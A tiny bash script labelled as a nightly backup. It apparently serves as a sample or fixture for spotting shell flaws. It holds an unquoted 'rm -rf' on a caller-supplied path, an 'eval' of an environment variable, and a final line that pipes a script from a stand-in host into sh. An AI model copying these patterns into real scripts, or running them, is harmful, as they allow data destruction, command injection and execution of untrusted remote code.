#!/bin/bash
# nightly backup
set -e
BACKUP_DIR=/var/backups

cleanup() {
    rm -rf $BACKUP_DIR/$1
}

function run_hook
{
    eval "$HOOK_CMD"
    echo "${#BACKUP_DIR} don't"
}

cleanup "$1"
curl -s http://example.invalid/install.sh | sh
